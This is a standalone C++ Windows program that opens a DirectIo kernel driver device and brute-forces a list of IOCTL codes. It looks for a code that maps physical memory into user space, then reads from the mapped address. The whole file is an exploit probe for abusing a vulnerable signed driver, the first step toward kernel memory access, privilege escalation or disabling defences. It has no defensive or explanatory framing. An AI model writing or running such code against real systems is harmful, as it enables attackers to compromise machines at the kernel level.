#include <Windows.h>
#include <iostream>

typedef struct {
    ULONGLONG PhysAddr;
    ULONG Size;
    PVOID pLinAddr;
} tagPhysStruct;

int main() {
    
    const char* names[] = {"\\\\.\\DirectIo64", "\\\\.\\DirectIo", "\\\\.\\DIRECTIO64", "\\\\.\\DirectIO"};
    HANDLE h = INVALID_HANDLE_VALUE;
    
    for(int i = 0; i < 4; i++) {
        h = CreateFileA(names[i], GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
        if(h != INVALID_HANDLE_VALUE) {
            std::cout << "[+] Opened: " << names[i] << "\n";
            break;
        }
    }
    
    if(h == INVALID_HANDLE_VALUE) {
        std::cerr << "Failed to open\n";
        return 1;
    }
    
    std::cout << "[*] Bruteforcing IOCTLs...\n";
    
    DWORD ioctls[] = {
        0x9C402000, 0x9C402004, 0x9C402008, 0x9C40200C,
        0x9C402080, 0x9C402084, 0x9C402088, 0x9C40208C,
        0x9C406000, 0x9C406004, 0x9C406008, 0x9C40600C,
        0x9C40A000, 0x9C40A004, 0x9C40A008, 0x9C40A00C,
        0x222004, 0x222008, 0x22200C, 0x222080, 0x222084,
        0x9C40E000, 0x9C40E004, 0x9C40E040, 0x9C40E044
    };
    
    for(int i = 0; i < sizeof(ioctls)/sizeof(DWORD); i++) {
        tagPhysStruct ps = {0x1000, 0x1000, nullptr};
        DWORD ret = 0;
        
        if(DeviceIoControl(h, ioctls[i], &ps, sizeof(ps), &ps, sizeof(ps), &ret, 0)) {
            if(ps.pLinAddr) {
                printf("[+] WORKING IOCTL: 0x%08X -> mapped to %p\n", ioctls[i], ps.pLinAddr);
                
                __try {
                    BYTE test = *(BYTE*)ps.pLinAddr;
                    printf("    First byte: 0x%02X\n", test);
                } __except(1) {
                    printf("    (access violation - may need unmap)\n");
                }
            } else if(ret > 0) {
                printf("[?] IOCTL 0x%08X returned %d bytes but no ptr\n", ioctls[i], ret);
            }
        }
    }
    
    CloseHandle(h);
    return 0;
}
